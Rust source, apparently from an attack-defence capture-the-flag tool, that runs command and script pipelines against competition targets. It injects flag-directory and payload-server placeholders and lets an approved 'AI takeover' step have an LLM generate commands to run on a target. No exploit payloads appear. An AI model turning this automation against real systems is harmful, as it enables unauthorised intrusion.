            self.pipe_active.lock().remove(&run_id);
            return;
        };
        let mut vars = caller_vars;
        vars.insert("target".to_string(), target.target_id.clone());
        vars.insert("target_host".to_string(), target.host.clone());
        if let Some(eid) = &entry_id {
            vars.insert("entry_id".to_string(), eid.clone());
        }
        if let Some(c) = cmd.as_deref().map(str::trim).filter(|c| !c.is_empty()) {
            vars.insert("cmd".to_string(), c.to_string());
        }
        let cfg_dir = self.require_config_dir().ok();
        let profile = cfg_dir
            .map(ProfileRegistry::new)
            .and_then(|r| r.resolve(None).ok());
        match profile.as_ref().and_then(|pf| pf.flag_dir_hint.clone()) {
            Some(fd) => {
                vars.insert("flag_dir".to_string(), fd);
            }
            None => notes
                .push("档案未声明 environment.得分物路径——{flag_dir} 占位符原样保留".to_string()),
        }
        if let Some(r) = profile
            .as_ref()
            .and_then(|pf| pf.round.as_ref())
            .and_then(|r| r.current_round(now_ms()))
        {
            vars.insert("round".to_string(), r.to_string());
        }
        // 载荷分发面占位符（payload_base/payload_token——批次 D 注入）：
        // pipe_run 前置闸已保服务在册，此处按现值注入（服务中途停服 =
        // 后续步渲染含字面占位符 → 步骤诚实失败，不做静默空串）。
        if def.steps.iter().any(|s| {
            s.args
                .values()
                .any(|v| v.contains("{payload_base}") || v.contains("{payload_token}"))
        }) && let Ok(Some(st)) = self.payload_state_cached()
            && st.enabled
        {
            let base = format!("http://{}:{}", primary_local_ip(), st.port);
            vars.insert("payload_base".to_string(), base);
            vars.insert("payload_token".to_string(), st.token);
        }

        // 步进循环。
        let mut ok = true;
        for s in &def.steps {
            // 步进间三检查：急停 / 操作员取消 / 赛后闸。
            if self.estop.load(Ordering::SeqCst) {
                notes.push("急停触发——本步未执行，后续步骤全部跳过".to_string());
                run.status = crate::model::pipe_run_status::CANCELLED.to_string();
                break;
            }
            if cancel.load(Ordering::SeqCst) {
                notes.push("操作员取消——后续步骤全部跳过".to_string());
                run.status = crate::model::pipe_run_status::CANCELLED.to_string();
                break;
            }
            if let Err(e) = self.ensure_match_live() {
                notes.push(format!("赛后闸: {e}——流水线暂停终止"));
                run.status = crate::model::pipe_run_status::CANCELLED.to_string();
                break;
            }
            // 声明降级链 v2 逐臂消费（§2.4：穷尽判据 = 声明臂序列全跑完——
            // 重试 → 备用端点 entry:alt → 备用方式 ai:takeover；臂间复查
            // 取消/急停——停车即时生效）。链外隐含首发一次（无臂 = 单次尝试，
            // 与 v1 无 degrade 同语义）。
            let arms =
                crate::model::parse_degrade_arms(&def.pipe_id, &s.step_id, &s.kind, &s.degrade)
                    .unwrap_or_default(); // 契约保存期已校验——此处防御性兜底空链
            let mut attempts: u32 = 1;
            let mut cur_entry = entry_id.clone();
            let mut step = self.pipe_run_step(s, cur_entry.as_deref(), timeout_secs, &vars);
            let mut step_ok = step.ok && step.expect_ok;
            if !step_ok {
                for arm in &arms {
                    if self.estop.load(Ordering::SeqCst) || cancel.load(Ordering::SeqCst) {
                        break;
                    }
                    match arm {
                        crate::model::DegradeArm::Retry(n) => {
                            for _ in 0..*n {
                                attempts += 1;
                                step = self.pipe_run_step(
                                    s,
                                    cur_entry.as_deref(),
                                    timeout_secs,
                                    &vars,
                                );
                                step_ok = step.ok && step.expect_ok;
                                if step_ok
                                    || self.estop.load(Ordering::SeqCst)
                                    || cancel.load(Ordering::SeqCst)
                                {
                                    break;
                                }
                            }
                            if !step_ok {
                                notes.push(format!("步骤 {} 臂 retry:{n} 耗尽仍败", s.step_id));
                            }
                        }
                        crate::model::DegradeArm::EntryAlt => {
                            match self.entry_alt_for(run.target_id.as_deref(), cur_entry.as_deref()) {
                                Some(alt) => {
                                    notes.push(format!(
                                        "步骤 {} 备用端点臂切换入口 {} → {}",
                                        s.step_id,
                                        cur_entry.as_deref().unwrap_or("-"),
                                        alt
                                    ));
                                    cur_entry = Some(alt);
                                    attempts += 1;
                                    step = self.pipe_run_step(s, cur_entry.as_deref(), timeout_secs, &vars);
                                    step_ok = step.ok && step.expect_ok;
                                    if !step_ok {
                                        notes.push(format!("步骤 {} 臂 entry:alt 仍败", s.step_id));
                                    }
                                }
                                None => notes.push(format!(
                                    "步骤 {} 臂 entry:alt 无备用入口（目标无其他已接线入口）——臂跳过",
                                    s.step_id
                                )),
                            }
                        }
                        crate::model::DegradeArm::AiTakeover => {
                            // 红线两闸：契约确认标记（保存期已闸——防御再查）
                            // + 运行期审批（显式 allow_takeover 当场批 / 挂靠
                            // 已批计划预授权）。任一缺席 = 停步告警，永不静默。
                            if !def.takeover_ack || !allow_takeover {
                                notes.push(format!(
                                    "步骤 {} 代班臂未过审批闸（契约确认={} 运行期授权={allow_takeover}）——停步告警，永不静默接管",
                                    s.step_id, def.takeover_ack
                                ));
                            } else {
                                match self.ai_takeover_step(
                                    s,
                                    cur_entry.as_deref(),
                                    timeout_secs,
                                    &vars,
                                    &step,
                                ) {
                                    Ok((t_step, cmd_len)) => {
                                        notes.push(format!(
                                            "步骤 {} AI 代班执行（生成命令 {cmd_len} 字节）——标记待修，机械修复后人工重跑交还",
                                            s.step_id
                                        ));
                                        step = t_step;
                                        step.taken_over = true;
                                        step_ok = step.ok && step.expect_ok;
                                        attempts += 1;
                                    }
                                    Err(e) => notes.push(format!(
                                        "步骤 {} AI 代班失败: {e}——停步告警",
                                        s.step_id
                                    )),
                                }
                            }
                        }
                    }
                    if step_ok {
                        break;
                    }
                }
            }
            step.attempts = attempts;
            if attempts > 1 {
                notes.push(format!(
                    "步骤 {} 降级链 {} 次尝试后{}",
                    s.step_id,
                    attempts,
                    if step_ok { "成功" } else { "仍失败" }
                ));
            }
            if !step_ok {
                ok = false;
                if !step.expect_ok {
                    notes.push(format!(
                        "步骤 {} expect 未命中——按 on_fail={}",
                        s.step_id, s.on_fail
                    ));
                }
                if s.on_fail == crate::model::action_on_fail::ABORT {
                    // 失败步本体先落档（它执行过），只裁后续。
                    run.steps.push(step);
                    notes.push(format!(
                        "步骤 {} 失败——on_fail=abort，后续步骤跳过",
                        s.step_id
                    ));
                    break;
                }
            }
            run.steps.push(step);
            save(&run); // 每步写透——运行中可读进度
        }
        if run.status == crate::model::pipe_run_status::RUNNING {
            run.status = if ok {
                crate::model::pipe_run_status::DONE.to_string()
            } else {
                crate::model::pipe_run_status::FAILED.to_string()
            };
        }
        // 取消/急停中止不算成功（ok 只由全步通过推导）。
        run.ok = ok && run.status != crate::model::pipe_run_status::CANCELLED;
        run.finished_ms = Some(now_ms());
        run.notes.extend(notes);
        save(&run);
        if let Some(d) = &dir {
            self.prune_pipe_runs(d);
        }
        self.pipe_active.lock().remove(&run_id);
    }

    /// 备用端点臂入口挑选（entry:alt）：同目标下除当前入口外、声明执行通道
    /// 的下一入口（清单序）；无 = None（臂诚实跳过，落注记）。
    fn entry_alt_for(&self, target_id: Option<&str>, current: Option<&str>) -> Option<String> {
        let tid = target_id?;
        let p = self.data_dir.as_ref()?;
        let (list, _) = crate::store::EntryStore::list(&StorePaths::new(p).entries_dir());
        list.into_iter()
            .find(|e| {
                e.target_id == tid && e.exec.is_some() && Some(e.entry_id.as_str()) != current
            })
            .map(|e| e.entry_id)
    }

    /// AI 代班单步（ai:takeover 备用方式臂）：host LLM（自持线程 spawn+join
    /// ——capture_leverage 同款契约形态）依步骤契约+失败现场生成替代命令
    /// → 经同入口 entry_exec 机械执行（expect 判定照走）。生成不可解析/
    /// 调用失败 = Err（臂落停步告警注记）。调用前置闸（契约确认 + 运行期
    /// 授权）在步进循环已查——本臂只管执行面。
    fn ai_takeover_step(
        &self,
        s: &crate::model::PipeStep,
        entry_id: Option<&str>,
        timeout_secs: Option<u64>,
        vars: &BTreeMap<String, String>,
        last: &PipeRunStep,
    ) -> Result<(PipeRunStep, usize), String> {
        if self.estop.load(Ordering::SeqCst) {
            return Err("急停冻结中——代班臂拒绝".to_string());
        }
        let Some(eid) = entry_id else {
            return Err("代班臂缺入口（exec 步 entry_id 缺席）——无法经执行通道代班".to_string());
        };
        let host = *self.host;
        let prompt = takeover_prompt(s, last);
        let req = serde_json::json!({
            "lane": "small",
            "messages": [{ "role": "user", "content": prompt }],
            "max_tokens": TAKEOVER_MAX_TOKENS,
            "timeout_ms": TAKEOVER_TIMEOUT_MS,
        })
        .to_string();
        // 自持线程同步等（宿主 llm_complete 契约——禁宿主 async executor
        // 线程直呼；join 无超时但宿主调用自带 timeout_ms 闸）。
        let attempt =
            std::thread::spawn(move || judge::host_llm_complete(&host, "gouchen", &req)).join();
        let reply = match attempt {
            Ok(Ok(r)) => r,
            Ok(Err(judge::JudgeFail::Estop)) => {
                return Err("急停冻结中——代班臂拒绝".to_string());
            }
            Ok(Err(e)) => return Err(format!("宿主 LLM 不可用: {e:?}")),
            Err(_) => return Err("代班线程 panic——停步告警".to_string()),
        };
        let Some(cmd) = takeover_parse_cmd(&reply.content) else {
            return Err("模型输出不可解析为命令（首行空/围栏内空）——停步告警".to_string());
        };
        let cmd_len = cmd.len();
        // 生成命令走既有 exec 臂真相源（临时步骤换 cmd——expect 判定口径
        // 与人写命令同源，不吃两套）。
        let mut s2 = s.clone();
        s2.args.insert("cmd".to_string(), cmd);
        let step = self.pipe_run_step(&s2, Some(eid), timeout_secs, vars);
        Ok((step, cmd_len))
    }

    /// 流水线单步执行（exec 步复用 entry_exec 单发循环；request 步走
    /// step_request_execute 共用真相源 + expects_code 检查）。expect 判定
    /// 基于记录内输出（判定与落档同源，不吃两套口径）。
    fn pipe_run_step(
        &self,
        s: &crate::model::PipeStep,
        entry_id: Option<&str>,
        timeout_secs: Option<u64>,
        vars: &BTreeMap<String, String>,
    ) -> PipeRunStep {
        let mk = |ok: bool,
                  expect_ok: bool,
                  code: Option<u16>,
                  latency_ms: Option<u64>,
                  output: String,
                  error: Option<String>| PipeRunStep {
            step_id: s.step_id.clone(),
            title: s.title.clone(),
            kind: s.kind.clone(),
            ok,
            expect_ok,
            attempts: 1,
            code,
            latency_ms,
            output_truncated: output.chars().count() > ACTION_STEP_OUTPUT_CAP,
            output: output.chars().take(ACTION_STEP_OUTPUT_CAP).collect(),
            error,
            taken_over: false,
        };
        let bad = |error: String| mk(false, true, None, None, String::new(), Some(error));
        match s.kind.as_str() {
            crate::model::pipe_step_kind::EXEC => {
                let Some(eid) = entry_id else {
                    return bad("exec 步缺 entry_id".to_string());
                };
                let tmpl = s.args.get("cmd").map(String::as_str).unwrap_or("{cmd}");
                let rendered = crate::model::render_placeholders(tmpl, vars);
                if rendered.contains("{cmd}") && !vars.contains_key("cmd") {
                    return bad("exec 步命令模板含 {cmd} 占位符且调用未给 cmd".to_string());
                }
                match self.entry_exec(eid, &rendered, timeout_secs, None) {
                    Ok(v) => {
                        let output = v["output"].as_str().unwrap_or_default().to_string();
                        let mut expect_ok = s
                            .expect
                            .output_contains
                            .iter()
                            .all(|needle| output.contains(needle.as_str()));
                        if let Some(want) = s.expect.expects_code {
                            expect_ok &= v["code"].as_u64() == Some(want as u64);
                        }
                        let ok = v["code"].as_u64().is_none_or(|c| (100..600).contains(&c));
                        mk(
                            ok,
                            expect_ok,
                            v["code"].as_u64().map(|c| c as u16),
                            v["latency_ms"].as_u64(),
                            output,
                            v["note"].as_str().map(|n| n.to_string()),
                        )
                    }
                    Err(e) => bad(e),
                }
            }
            crate::model::pipe_step_kind::REQUEST => {
                match Self::step_request_execute(&s.args, vars, timeout_secs) {
                    Ok(r) => {
                        let mut expect_ok = s
                            .expect
                            .output_contains
                            .iter()
                            .all(|needle| r.body.contains(needle.as_str()));
                        if let Some(want) = s.expect.expects_code {
                            expect_ok &= r.code == want;
                        }
                        mk(
                            true,
                            expect_ok,
                            Some(r.code),
                            Some(r.latency_ms),
                            r.body,
                            r.body_truncated.then(|| "响应体触读取帽截断".to_string()),
                        )
                    }
                    Err(e) => bad(e),
                }
            }
            crate::model::pipe_step_kind::SCRIPT => {
                // 脚本步（批次 D 接线）：载荷成员在操作机本地执行——解释器 +
                // 参数模板（{payload_path}/{target} 等占位符注入）；expect
                // 口径 output_contains 命中输出 / expects_code 对 exit code
                //（非 HTTP 码）；exit code 非零 = 步骤失败。
                let Some(pid) = s.args.get("payload_id") else {
                    return bad(
                        "script 步缺 payload_id（载荷成员——先 payload_add 入库）".to_string()
                    );
                };
                let Some(interp) = s.args.get("interp") else {
                    return bad("script 步缺 interp（解释器——python/sh/cmd…）".to_string());
                };
                let step_timeout = s
                    .args
                    .get("timeout_secs")
                    .and_then(|v| v.parse::<u64>().ok())
                    .or(timeout_secs);
                match self.script_execute(
                    pid,
                    interp,
                    s.args.get("args").map(String::as_str),
                    s.args.get("ext").map(String::as_str),
                    step_timeout,
                    vars,
                ) {
                    Ok(r) => {
                        let output = r["output"].as_str().unwrap_or_default().to_string();
                        let mut expect_ok = s
                            .expect
                            .output_contains
                            .iter()
                            .all(|needle| output.contains(needle.as_str()));
                        if let Some(want) = s.expect.expects_code {
                            expect_ok &= r["code"].as_i64() == Some(want as i64);
                        }
                        let code = r["code"].as_i64();
                        mk(
                            code == Some(0),
                            expect_ok,
                            code.and_then(|c| u16::try_from(c).ok()),
                            r["latency_ms"].as_u64(),
                            output,
                            match code {
                                Some(0) | None => None,
                                Some(c) => Some(format!("脚本退出码 {c}")),
                            },
                        )
                    }
                    Err(e) => bad(e),
                }
            }
            other => bad(format!("未知步骤 kind: {other}")),
        }
    }

    /// 运行实例清单（pipe_runs 臂）：帽内记录新在前投影 + 破损文件注记 +
    /// 在场活动实例（running 态标 active——取消句柄在册）。
    pub fn pipe_runs(&self) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        self.prune_pipe_runs(&p.pipe_runs_dir()); // 帽裁（终态收口外的兜底触发点）
        let (items, notes) = PipeRunStore::list(&p.pipe_runs_dir());
        let active = self.pipe_active.lock();
        let listed: Vec<serde_json::Value> = items
            .iter()
            .map(|r| {
                let mut v = r.project();
                if active.contains_key(&r.run_id) {
                    v["active"] = serde_json::json!(true);
                }
                v
            })
            .collect();
        Ok(serde_json::json!({
            "count": listed.len(),
            "items": listed,
            "notes": notes,
        }))
    }

    /// 单条运行实例详情（pipe_run_get 臂——进度/全步骤记录）。
    pub fn pipe_run_get(&self, run_id: &str) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        let r = PipeRunStore::load(&p.pipe_runs_dir(), run_id)?
            .ok_or_else(|| format!("运行实例不存在: {run_id}"))?;
        let mut v = serde_json::to_value(&r).map_err(|e| format!("运行实例投影失败: {e}"))?;
        if self.pipe_active.lock().contains_key(run_id) {
            v["active"] = serde_json::json!(true);
        }
        Ok(v)
    }

    /// 取消运行实例（pipe_cancel 臂）：置取消旗标——worker 步进间检查
    /// （当前步跑完当前尝试即停，后续步骤跳过、实例终态 cancelled）。非
    /// running 实例（已完成/不存在）诚实报——不幂等假成功。
    pub fn pipe_cancel(&self, run_id: &str) -> Result<serde_json::Value, String> {
        let flag = self.pipe_active.lock().get(run_id).cloned();
        match flag {
            Some(f) => {
                f.store(true, Ordering::SeqCst);
                Ok(serde_json::json!({
                    "run_id": run_id,
                    "cancel_requested": true,
                    "note": "取消旗标已置——worker 步进间生效（当前步跑完当前尝试即停）",
                }))
            }
            None => Err(format!(
                "运行实例不在执行中: {run_id}（已完成或不存在——pipe_run_get 查终态）"
            )),
        }
    }

    /// 运行实例帽裁（>帽删最旧——started_ms 升序尾段；与动作史同规）。
    fn prune_pipe_runs(&self, dir: &std::path::Path) {
        let (runs, _) = PipeRunStore::list(dir);
        if runs.len() <= ACTION_RUNS_CAP {
            return;
        }
        for r in runs.iter().skip(ACTION_RUNS_CAP) {
            let _ = std::fs::remove_file(dir.join(format!("{}.json", r.run_id)));
        }
    }

    // -----------------------------------------------------------------------
    // 诊断巡检闭环（批次五 B）
    // -----------------------------------------------------------------------

    /// 失败流水线诊断（diag_run 臂）：机械首坏步定位恒先行（零 LLM），
    /// AI 臂（host 可用才走）给根因假设 + 契约修订提案。红线：提案只落
    /// 诊断档供人执行 pipe_save——插件永不自动应用（数据级热更也走人工）。
    pub fn diag_run(&self, run_id: &str) -> Result<serde_json::Value, String> {
        // 急停前置直查（LLM 臂是外部调用——fail-fast 在进线程前；
        // JudgeFail::Estop 臂是纵深防御）。
        if self.estop.load(Ordering::SeqCst) {
            return Err("急停冻结中——先释放急停再诊断".to_string());
        }
        let p = self.require_data_dir()?;
        let run = PipeRunStore::load(&p.pipe_runs_dir(), run_id)?
            .ok_or_else(|| format!("运行实例不存在: {run_id}"))?;
        if run.status == crate::model::pipe_run_status::RUNNING {
            return Err("实例仍在执行中——终态后才能诊断（pipe_run_get 查进度）".to_string());
        }
        let first_bad = run
            .steps
            .iter()
            .position(|s| !s.ok || !s.expect_ok)
            .ok_or_else(|| {
                format!(
                    "实例 {run_id} 无失败步骤——无可诊断（status={} ok={}）",
                    run.status, run.ok
                )
            })?;

        // ---- 机械臂（恒先行）：首坏步现场 + 症状标记 ----
        let bad = &run.steps[first_bad];
        let contract = self
            .load_pipes()?
            .0
            .into_iter()
            .find(|d| d.pipe_id == run.pipe_id);
        let mut symptoms: Vec<String> = Vec::new();
        if !bad.ok {
            if let Some(code) = bad.code {
                symptoms.push(format!("exit/HTTP code={code}"));
            }
            if let Some(e) = &bad.error {
                symptoms.push(format!("error 原文: {e}"));
            }
            symptoms.push("传输层失败".to_string());
        }
        if !bad.expect_ok && bad.ok {
            // expect 未命中——对照契约 expect 列出未命中子串（契约缺席 =
            // 诚实注记，不猜）。
            match contract
                .as_ref()
                .and_then(|d| d.steps.iter().find(|st| st.step_id == bad.step_id))
            {
                Some(st) => {
                    for needle in &st.expect.output_contains {
                        if !bad.output.contains(needle.as_str()) {
                            symptoms.push(format!("expect 未命中子串: {needle:?}"));
                        }
                    }
                    if let Some(want) = st.expect.expects_code
                        && bad.code != Some(want)
                    {
                        symptoms.push(format!(
                            "expect code 不符: 期望 {want} 实得 {}",
                            bad.code
                                .map(|c| c.to_string())
                                .unwrap_or_else(|| "-".into())
                        ));
                    }
                }
                None => symptoms.push("契约缺席或步骤已改——expect 对照不可用".to_string()),
            }
        }
        if bad.taken_over {
            symptoms.push("该步曾 AI 代班执行（标记待修——机械修复后人工重跑交还）".to_string());
        }
        if bad.attempts > 1 {
            symptoms.push(format!("降级链 {} 次尝试仍未过", bad.attempts));
        }
        if symptoms.is_empty() {
            symptoms.push("传输成功且 expect 判定败——输出内容与断言不符（见 output）".to_string());
        }

        let steps_summary: Vec<crate::model::DiagStep> = run
            .steps
            .iter()
            .map(|s| crate::model::DiagStep {
                step_id: s.step_id.clone(),
                kind: s.kind.clone(),
                ok: s.ok,
                expect_ok: s.expect_ok,
                attempts: s.attempts,
                taken_over: s.taken_over,
            })
            .collect();

        // ---- AI 臂（host 可用才走，自持线程 spawn+join）----
        let run_desc = format!(
            "流水线 {}（{}）终态={} 目标={}",
            run.pipe_id,
            run.pipe_title,
            run.status,
            run.target_id.as_deref().unwrap_or("-")
        );
        let steps_desc = diag_steps_desc(&run.steps);
        let first_bad_desc = diag_first_bad_desc(bad);
        let llm_attempt = {
            let host = *self.host;
            std::thread::spawn(move || {
                let req = serde_json::json!({
                    "lane": "small",
                    "messages": [{
                        "role": "user",
                        "content": diag_prompt(&run_desc, &steps_desc, &first_bad_desc),
                    }],
                    "max_tokens": DIAG_MAX_TOKENS,
                    "timeout_ms": DIAG_TIMEOUT_MS,
                })
                .to_string();
                judge::host_llm_complete(&host, "gouchen", &req)
            })
            .join()
        };
        let mut notes: Vec<String> = Vec::new();
        let ai = match llm_attempt {
            Ok(Ok(reply)) => match diag_parse(&reply.content) {
                Some(mut concl) => {
                    let model_tag = reply.model.as_deref().unwrap_or("");
                    if !model_tag.is_empty() {
                        concl["model"] = serde_json::json!(model_tag);
                    }
                    notes.push(format!(
                        "LLM 诊断（lane=small，token in {} out {}）",
                        reply.input_tokens, reply.output_tokens
                    ));
                    Some(concl)
                }
                None => {
                    notes.push("模型输出不可解析为诊断 JSON——机械结论直出".to_string());
                    None
                }
            },
            Ok(Err(judge::JudgeFail::Estop)) => {
                return Err("急停冻结中——诊断中止（机械结论未落档）".to_string());
            }
            Ok(Err(judge::JudgeFail::NotWired)) => {
                notes.push("宿主 llm_complete 未接线——机械结论直出".to_string());
                None
            }
            Ok(Err(judge::JudgeFail::ModelFailed(e))) => {
                notes.push(format!("模型调用失败（{e}）——机械结论直出"));
                None
            }
            Ok(Err(judge::JudgeFail::Invalid(e))) => {
                notes.push(format!("请求组装被宿主拒（{e}）——机械结论直出"));
                None
            }
            Err(_join) => {
                notes.push("LLM 线程异常退出——机械结论直出".to_string());
                None
            }
        };

        // ---- 落档（红线：提案只在档里，契约文件零触碰）----
        let ts = now_ms();
        let diag_id = format!("d{ts}_{run_id}");
        let rec = crate::model::DiagRecord {
            schema_version: crate::model::DIAG_SCHEMA_VERSION,
            diag_id: diag_id.clone(),
            run_id: run.run_id.clone(),
            pipe_id: run.pipe_id.clone(),
            target_id: run.target_id.clone(),
            status: run.status.clone(),
            created_ms: ts,
            first_bad_step: bad.step_id.clone(),
            symptoms,
            steps_summary,
            ai,
            notes,
        };
        DiagStore::save(&p.diagnostics_dir(), &rec)?;

        // 源实例注记留痕（终态实例——worker 已收尾，无并发写竞争）。
        let mut run_marked = run.clone();
        run_marked.notes.push(format!(
            "诊断已出档 {diag_id}（提案永不自动应用——人工执行 pipe_save 才生效）"
        ));
        let _ = PipeRunStore::save(&p.pipe_runs_dir(), &run_marked);

        let mut v = serde_json::to_value(&rec).map_err(|e| format!("诊断档投影失败: {e}"))?;
        v["ai_available"] = serde_json::json!(rec.ai.is_some());
        Ok(v)
    }

    // -----------------------------------------------------------------------
    // 复盘 + 赛后战报导出（批次五 C）
    // -----------------------------------------------------------------------

    /// 机械统计内核（recap_run 与战报 README 同源——统计数字只此一份）。
    fn recap_stats(&self) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        // 议题：总量 + 状态分布。
        let (issues_total, issues_by_status) = self.with_issues(|st| {
            let mut by: BTreeMap<String, u64> = BTreeMap::new();
            for i in st.all() {
                *by.entry(i.status.clone()).or_insert(0) += 1;
            }
            (st.all().len(), by)
        });
        // 结论分布 / 得分物 / 缴获 / 流水线（全部直读 store——零过滤口径）。
        let verdicts = self.verdict_counts();
        let (flags, _fnotes) = FlagStore::list(&p.flags_dir());
        let mut flags_by_state: BTreeMap<String, u64> = BTreeMap::new();
        for f in &flags {
            *flags_by_state.entry(f.state.clone()).or_insert(0) += 1;
        }
        let (captures, _cnotes) = CaptureStore::list(&p.captures_dir());
        let (runs, _rnotes) = PipeRunStore::list(&p.pipe_runs_dir());
        let mut pipes_by_status: BTreeMap<String, u64> = BTreeMap::new();
        let mut pipes_ok = 0u64;
        let mut pipes_terminal = 0u64;
        for r in &runs {
            *pipes_by_status.entry(r.status.clone()).or_insert(0) += 1;
            if r.status != crate::model::pipe_run_status::RUNNING {
                pipes_terminal += 1;
                if r.ok {
                    pipes_ok += 1;
                }
            }
        }
        let rules = self.rule_stats(None)?;
        let usage = self.usage_today();
        Ok(serde_json::json!({
            "issues": {
                "total": issues_total,
                "by_status": issues_by_status,
            },
            "verdicts": verdicts,
            "flags": {
                "total": flags.len(),
                "by_state": flags_by_state,
            },
            "captures": {"total": captures.len()},
            "pipes": {
                "total": runs.len(),
                "by_status": pipes_by_status,
                "terminal": pipes_terminal,
                "ok": pipes_ok,
                "ok_rate_pct": pipes_ok
                    .checked_mul(100)
                    .and_then(|v| v.checked_div(pipes_terminal))
                    .unwrap_or(0),
            },
            "rules": rules,
            "usage": {
                "input_tokens": usage.input_tokens,
                "output_tokens": usage.output_tokens,
                "llm_calls": usage.llm_calls,
            },
        }))
    }

    /// 赛后复盘（recap_run 臂）：机械统计恒直出（零 LLM）；host 可用 =
    /// LLM 叙事追加（事后非实时——不在任何热路径）；无模型 = 统计直出。
    pub fn recap_run(&self) -> Result<serde_json::Value, String> {
        if self.estop.load(Ordering::SeqCst) {
            return Err("急停冻结中——先释放急停再复盘".to_string());
        }
        let stats = self.recap_stats()?;
        // LLM 叙事臂（自持线程 spawn+join——事后非实时，失败不遮统计）。
        let llm_attempt = {
            let host = *self.host;
            let stats_text = stats.to_string();
            std::thread::spawn(move || {
                let req = serde_json::json!({
                    "lane": "small",
                    "messages": [{
                        "role": "user",
                        "content": recap_prompt(&stats_text),
                    }],
                    "max_tokens": RECAP_MAX_TOKENS,
                    "timeout_ms": RECAP_TIMEOUT_MS,
                })
                .to_string();
                judge::host_llm_complete(&host, "gouchen", &req)
            })
            .join()
        };
        let mut notes: Vec<String> = Vec::new();
        let narrative = match llm_attempt {
            Ok(Ok(reply)) => {
                let text = reply.content.trim();
                if text.is_empty() {
                    notes.push("模型输出空白——机械统计直出".to_string());
                    None
                } else {
                    let clipped: String = text.chars().take(RECAP_NARRATIVE_CHARS_CAP).collect();
                    notes.push(format!(
                        "LLM 叙事（lane=small，token in {} out {}）",
                        reply.input_tokens, reply.output_tokens
                    ));
                    Some(clipped)
                }
            }
            Ok(Err(judge::JudgeFail::Estop)) => {
                return Err("急停冻结中——复盘中止".to_string());
            }
            Ok(Err(judge::JudgeFail::NotWired)) => {
                notes.push("宿主 llm_complete 未接线——机械统计直出".to_string());
                None
            }
            Ok(Err(judge::JudgeFail::ModelFailed(e))) => {
                notes.push(format!("模型调用失败（{e}）——机械统计直出"));
                None
            }
            Ok(Err(judge::JudgeFail::Invalid(e))) => {
                notes.push(format!("请求组装被宿主拒（{e}）——机械统计直出"));
                None
            }
            Err(_join) => {
                notes.push("LLM 线程异常退出——机械统计直出".to_string());
                None
            }
        };
        let had_narrative = narrative.is_some();
        let mut v = serde_json::json!({
            "generated_ms": now_ms(),
            "stats": stats,
            "notes": notes,
        });
        if let Some(n) = narrative {
            v["narrative"] = serde_json::json!(n);
        }
        self.key_event(
            "recap_run",
            None,
            serde_json::json!({"narrative": had_narrative}),
        );
        Ok(v)
    }

    /// 赛后战报导出（dossier_export 臂）：自包含目录——README / timeline /
    /// audit/（事件+升格台账照搬）/ records/（议题研判全档〔analysis_file
    /// 批次二预留消费点〕+ 流水线实例 + 得分物 + 入口 + 缴获 + 诊断档）/
    /// usage.csv。只读复制不动数据面；每次导出新目录（同毫秒碰撞追加
    /// 序号）不覆盖既有。LLM 零参与（机械拼装——不受 estop 冻结语义绑架）。
    pub fn dossier_export(&self) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        let ds = self.dataset_status();
        let label = ds["season_label"]
            .as_str()
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .unwrap_or("dataset");
        let mut seg: String = label
            .chars()
            .take(40)
            .map(|c| {
                if c.is_ascii_alphanumeric() || c == '-' || c == '_' {
                    c
                } else {
                    '_'
                }
            })
            .collect();
        if seg.is_empty() {
            seg = "dataset".into();
        }
        let root = p.dossiers_dir();
        std::fs::create_dir_all(&root)
            .map_err(|e| format!("战报根目录创建失败 {}: {e}", root.display()))?;
        let ts = now_ms();
        let mut dir = root.join(format!("{ts}_{seg}"));
        let mut n = 2;
        while dir.exists() {
            dir = root.join(format!("{ts}_{seg}-{n}"));
            n += 1;
            if n > 100 {
                return Err("战报目录命名碰撞超限——时钟异常？".to_string());
            }
        }
        for sub in [
            "audit",
            "records/issues",
            "records/pipe_runs",
            "records/flags",
            "records/entries",
            "records/captures",
            "records/diagnostics",
        ] {
            std::fs::create_dir_all(dir.join(sub))
                .map_err(|e| format!("战报子目录创建失败 {sub}: {e}"))?;
        }

        // ---- records/：研判全档（analysis_file 启用）+ 台账照搬 ----
        let mut manifest: Vec<serde_json::Value> = Vec::new();
        let mut analyzed = 0usize;
        let issues: Vec<crate::model::Issue> =
            self.with_issues(|st| st.all().iter().map(|i| (*i).clone()).collect());
        for i in &issues {
            let mut row = serde_json::json!({
                "issue_id": i.issue_id,
                "path": i.path,
                "rule_id": i.rule_id,
                "status": i.status,
                "target_id": i.target_id,
            });
            match self.analysis_file(&i.issue_id)? {
                Some(f) => {
                    let body = serde_json::to_string_pretty(&f)
                        .map_err(|e| format!("研判档序列化失败 {}: {e}", i.issue_id))?;
                    std::fs::write(
                        dir.join("records")
                            .join("issues")
                            .join(format!("{}.json", i.issue_id)),
                        body,
                    )
                    .map_err(|e| format!("研判档写盘失败 {}: {e}", i.issue_id))?;
                    row["analysis"] = serde_json::json!(true);
                    analyzed += 1;
                }
                None => {
                    row["analysis"] = serde_json::json!(false);
                }
            }
            manifest.push(row);
        }
        std::fs::write(
            dir.join("records").join("issues_manifest.json"),
            serde_json::to_string_pretty(&serde_json::json!({
                "issues_total": issues.len(),
                "with_analysis": analyzed,
                "items": manifest,
            }))
            .map_err(|e| format!("议题清单序列化失败: {e}"))?,
        )
        .map_err(|e| format!("议题清单写盘失败: {e}"))?;
        let mut files = 1usize + issues.len();
        // 台账目录照搬（.json 平文件逐个复制——非 json/破损诚实跳过注记）。
        let mut copy_notes: Vec<String> = Vec::new();
        let copies = [
            (p.pipe_runs_dir(), dir.join("records").join("pipe_runs")),
            (p.flags_dir(), dir.join("records").join("flags")),
            (p.entries_dir(), dir.join("records").join("entries")),
            (p.captures_dir(), dir.join("records").join("captures")),
            (p.diagnostics_dir(), dir.join("records").join("diagnostics")),
        ];
        for (src, dst) in copies {
            files += copy_json_dir(&src, &dst, &mut copy_notes);
        }

        // ---- audit/：事件流水 + 升格台账照搬（缺席 = 跳过）----
        for src in [
            p.events_file(),
            p.events_rotated_file(),
            p.defense_promote_events_file(),
        ] {
            if src.is_file() {
                let dst = dir.join("audit").join(src.file_name().unwrap());
                std::fs::copy(&src, &dst)
                    .map_err(|e| format!("审计照搬失败 {}: {e}", src.display()))?;
                files += 1;
            }
        }

        // ---- timeline.md：事件流水投影（最新 300 行——全量看 audit/）----
        let mut ev_lines: Vec<String> = Vec::new();
